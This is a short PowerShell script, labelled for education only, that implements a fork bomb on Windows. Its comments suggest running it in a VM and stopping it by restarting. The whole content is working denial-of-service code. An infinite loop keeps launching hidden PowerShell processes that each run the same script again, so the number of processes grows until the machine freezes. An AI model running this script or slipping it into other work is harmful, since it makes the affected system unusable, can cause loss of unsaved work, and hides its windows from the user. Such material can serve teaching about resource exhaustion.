# Fork bomb for Windows (PowerShell) - for education only.
# Run it in a VM or a test machine. It can freeze the whole system.
# Stop it by restarting the machine.

while ($true) {
    Start-Process powershell -ArgumentList "-NoProfile", "-File", "`"$PSCommandPath`"" -WindowStyle Hidden
}
